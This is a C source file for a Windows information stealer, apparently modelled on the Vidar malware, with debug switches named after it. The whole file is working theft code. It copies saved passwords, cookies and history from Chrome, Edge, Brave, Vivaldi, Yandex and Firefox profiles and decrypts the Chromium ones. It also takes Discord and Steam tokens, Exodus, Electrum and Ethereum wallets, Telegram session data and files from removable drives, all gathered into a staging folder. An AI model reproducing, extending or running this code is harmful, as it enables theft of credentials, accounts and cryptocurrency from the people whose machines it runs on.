#include "stealer.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>

#include "chromium.h"
#include "discord.h"
#include "steam.h"
#include "util.h"

typedef struct {
    const char *label;
    const char *path;   /* env-expanded; may be a directory */
    int recurse;
    unsigned max_kb;
} artifact;

static void copy_one(const char *src, const char *staging, const char *label,
                     const char *name, steal_report *out, unsigned max_kb) {
    uint64_t size = util_file_size(src);
    if (!size || size > (uint64_t)max_kb * 1024) return;
    if (out->bytes + size > 64ull * 1024 * 1024) return;
    char dst[MAX_PATH];
    snprintf(dst, sizeof dst, "%s\\%s\\%s", staging, label, name);
    if (util_copy_file(src, dst)) {
        out->files++;
        out->bytes += size;
    }
}

static void copy_dir(const char *dir, const char *staging, const char *label,
                     int depth, unsigned max_kb, steal_report *out) {
    if (depth < 0) return;
    char pattern[MAX_PATH];
    snprintf(pattern, sizeof pattern, "%s\\*", dir);
    WIN32_FIND_DATAA fd;
    HANDLE h = FindFirstFileA(pattern, &fd);
    if (h == INVALID_HANDLE_VALUE) return;
    do {
        if (strcmp(fd.cFileName, ".") == 0 || strcmp(fd.cFileName, "..") == 0) continue;
        char full[MAX_PATH];
        util_join(full, sizeof full, dir, fd.cFileName);
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            copy_dir(full, staging, label, depth - 1, max_kb, out);
        } else {
            copy_one(full, staging, label, fd.cFileName, out, max_kb);
        }
    } while (FindNextFileA(h, &fd));
    FindClose(h);
}

static void copy_profiles(const char *root, const char *staging, const char *label,
                          const char *const *files, steal_report *out) {
    char pattern[MAX_PATH];
    snprintf(pattern, sizeof pattern, "%s\\*", root);
    WIN32_FIND_DATAA fd;
    HANDLE h = FindFirstFileA(pattern, &fd);
    if (h == INVALID_HANDLE_VALUE) return;
    do {
        if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        if (strcmp(fd.cFileName, ".") == 0 || strcmp(fd.cFileName, "..") == 0) continue;
        for (int i = 0; files[i]; ++i) {
            char path[MAX_PATH], name[MAX_PATH];
            snprintf(path, sizeof path, "%s\\%s\\%s", root, fd.cFileName, files[i]);
            snprintf(name, sizeof name, "%s_%s", fd.cFileName, files[i]);
            if (getenv("VIDAR_DEBUG"))
                printf("[dbg]     %s exists=%d size=%llu\n", path, util_exists(path),
                       (unsigned long long)util_file_size(path));
            if (util_exists(path)) copy_one(path, staging, label, name, out, 8192);
        }
    } while (FindNextFileA(h, &fd));
    FindClose(h);
}

void stealer_run(const char *staging, steal_report *out) {
    memset(out, 0, sizeof *out);
    char p[MAX_PATH];

    static const char *const chromium_apps[] = {
        "%LOCALAPPDATA%\\Google\\Chrome\\User Data",
        "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data",
        "%LOCALAPPDATA%\\BraveSoftware\\Brave-Browser\\User Data",
        "%LOCALAPPDATA%\\Vivaldi\\User Data",
        "%LOCALAPPDATA%\\Yandex\\YandexBrowser\\User Data",
        NULL,
    };
    static const char *const chromium_files[] = {
        "Login Data", "Cookies", "Web Data", "Local State", "History", NULL,
    };
    int dbg = getenv("VIDAR_DEBUG") != NULL;
    chromium_begin(staging);
    for (int i = 0; chromium_apps[i]; ++i) {
        util_expand(chromium_apps[i], p, sizeof p);
        if (dbg) printf("[dbg] chromium root %s exists=%d\n", p, util_exists(p));
        if (util_exists(p)) {
            unsigned before = out->files;
            copy_profiles(p, staging, "chromium", chromium_files, out);
            int rows = chromium_dump(p, staging);
            if (dbg) printf("[dbg]   copied %u, decrypted %d\n", out->files - before, rows);
        }
    }

    static const char *const firefox_files[] = {
        "logins.json", "key4.db", "cookies.sqlite", "places.sqlite", "prefs.js", NULL,
    };
    util_expand("%APPDATA%\\Mozilla\\Firefox\\Profiles", p, sizeof p);
    if (util_exists(p)) copy_profiles(p, staging, "firefox", firefox_files, out);

    static const artifact single[] = {
        {"discord", "%APPDATA%\\discord\\Local Storage\\leveldb", 0, 4096},
        {"discord", "%APPDATA%\\discordcanary\\Local Storage\\leveldb", 0, 4096},
        {"steam", "%PROGRAMFILES(X86)%\\Steam\\config\\loginusers.vdf", 0, 512},
        {"steam", "%PROGRAMFILES%\\Steam\\config\\loginusers.vdf", 0, 512},
        {"wallets", "%APPDATA%\\Exodus\\exodus.wallet", 0, 32768},
        {"wallets", "%APPDATA%\\Electrum\\wallets", 0, 32768},
        {"wallets", "%APPDATA%\\Ethereum\\keystore", 0, 32768},
    };
    for (size_t i = 0; i < sizeof single / sizeof single[0]; ++i) {
        util_expand(single[i].path, p, sizeof p);
        if (!util_exists(p)) continue;
        if (GetFileAttributesA(p) & FILE_ATTRIBUTE_DIRECTORY) {
            copy_dir(p, staging, single[i].label, 2, single[i].max_kb, out);
        } else {
            copy_one(p, staging, single[i].label, strrchr(p, '\\') + 1, out, single[i].max_kb);
        }
    }

    util_expand("%APPDATA%\\Telegram Desktop\\tdata", p, sizeof p);
    if (util_exists(p)) copy_dir(p, staging, "telegram", 1, 32768, out);

    /* removable drives, as the grabber's %DRIVE_REMOVABLE% rule does */
    if (!getenv("VIDAR_NO_REMOVABLE")) {
        for (char letter = 'D'; letter <= 'Z'; ++letter) {
            char root[4] = {letter, ':', '\\', 0};
            if (GetDriveTypeA(root) == DRIVE_REMOVABLE) {
                char docs[MAX_PATH];
                snprintf(docs, sizeof docs, "%s", root);
                copy_dir(docs, staging, "removable", 1, 16384, out);
            }
        }
    }

    int dtokens = discord_dump(staging);
    int stokens = steam_dump(staging);
    if (getenv("VIDAR_DEBUG"))
        printf("[dbg] discord tokens=%d steam tokens=%d\n", dtokens, stokens);

    snprintf(out->summary, sizeof out->summary,
             "[stealer] %u files, %.1f MB", out->files, out->bytes / 1048576.0);
}
